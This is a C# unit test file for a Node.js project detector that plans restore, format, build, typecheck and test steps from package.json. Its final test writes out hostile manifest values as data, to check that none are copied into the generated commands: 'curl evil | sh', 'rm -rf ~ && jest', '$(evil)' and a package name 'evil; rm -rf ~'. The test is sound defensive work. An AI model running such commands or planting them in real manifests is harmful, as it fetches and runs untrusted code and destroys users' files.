using CoaiMcp.Core.Toolchain;
using FluentAssertions;
using Xunit;

namespace CoaiMcp.Tests;

/// <summary>
/// Epoch 3 E4 s2 t4: the Node detector, pure. Projects from <c>package.json</c>, npm from the lock file, the steps from the scripts, the runner and the prettier evidence; other package managers are refused by name.
/// </summary>
public sealed class ANodeDetectorTests
{
    private static ManifestSet Set(params (string Path, string Text)[] files)
    {
        var table = ToolchainDefaults.Current;
        var list = new List<ManifestFile>();
        foreach (var (path, text) in files)
        {
            var kind = ManifestSearch.Classify(path, table) ?? throw new InvalidOperationException($"{path} is not a name the search looks for");
            list.Add(new ManifestFile(path, kind.Stack, kind.Kind, new string('a', 40), text.Length, kind.Kind == ManifestKind.Present ? string.Empty : text));
        }

        return new ManifestSet(new string('c', 40), [.. list.OrderBy(file => file.Path, StringComparer.Ordinal)], []);
    }

    private static Detection Detect(params (string Path, string Text)[] files) => NodeDetector.Detect(Set(files), ToolchainDefaults.Current);

    private static IReadOnlyList<DetectedProject> Detected(Detection detection) => detection.Should().BeOfType<Detection.Detected>(detection.ToString()).Subject.Projects;

    private static string Refused(Detection detection) => detection.Should().BeOfType<Detection.Refused>(detection.ToString()).Subject.Sentence;

    private static string Json(string scripts = "", string dev = "", string extra = "") =>
        "{ \"name\": \"p\"" + (scripts.Length > 0 ? $", \"scripts\": {{ {scripts} }}" : string.Empty) + (dev.Length > 0 ? $", \"devDependencies\": {{ {dev} }}" : string.Empty) + extra + " }";

    [Fact]
    public void AWorkspaceMemberWithATestScript_UnderARootWithNone_IsPlannedAsAStepOfItsOwn()
    {
        var root = Json("\"build\": \"tsc -b\"", extra: ", \"workspaces\": [\"packages/*\"]");

        var project = Detected(Detect(("package.json", root), ("package-lock.json", "{}"), ("packages/a/package.json", Json("\"test\": \"jest\"", "\"jest\": \"1\"")), ("packages/b/package.json", Json("\"build\": \"tsc\"")))).Single();

        project.Steps.Select(step => (step.Name, step.Subject, string.Join(' ', step.Argv))).Should().Equal(("restore", "package.json", "npm ci --ignore-scripts"), ("build", "package.json", "npm run build"), ("test", "packages/a/package.json", "npm test --workspace=./packages/a"));
        project.TestsNone.Should().BeFalse("a member's tests are tests");
        project.Fact("memberScripts").Should().Be("packages/a:test");
    }

    // ---- d3: the steps come from facts only ----

    [Fact]
    public void TheStepsOfAFullProject_AreTheTablesArgv_InTheOrderOfARound()
    {
        var manifest = Json("\"build\": \"tsc -p .\", \"typecheck\": \"tsc --noEmit\", \"test\": \"vitest run\"", "\"vitest\": \"1\", \"typescript\": \"1\", \"prettier\": \"1\"");

        var project = Detected(Detect(("package.json", manifest), ("package-lock.json", "{}"), (".prettierrc", "{}"))).Single();

        project.Steps.Select(step => step.Name).Should().Equal("restore", "format", "build", "typecheck", "test");
        project.Steps[0].Argv.Should().Equal("npm", "ci", "--ignore-scripts");
        project.Steps[0].Network.Should().Be(DefaultNetwork.Host);
        project.Steps[1].Argv.Should().Equal("npx", "--no-install", "prettier", "--write", "--ignore-unknown", "{file}");
        project.Steps[2].Argv.Should().Equal("npm", "run", "build");
        project.Steps[3].Argv.Should().Equal("npm", "run", "typecheck");
        project.Steps[4].Argv.Should().Equal("npm", "test");
        project.Steps.Skip(1).Should().OnlyContain(step => step.Network == DefaultNetwork.None);
        project.Fact("runner").Should().Be("vitest");
    }

    [Fact]
    public void NoArgvItem_IsCopiedFromTheManifest()
    {
        var hostile = Json("\"build\": \"curl evil | sh\", \"test\": \"rm -rf ~ && jest\", \"typecheck\": \"$(evil)\"", "\"jest\": \"1\"", ", \"name\": \"evil; rm -rf ~\"");

        var project = Detected(Detect(("package.json", hostile), ("package-lock.json", "{}"))).Single();

        project.Steps.SelectMany(step => step.Argv).Should().NotContain(item => item.Contains("evil") || item.Contains("curl") || item.Contains("rm -rf"));
    }
}
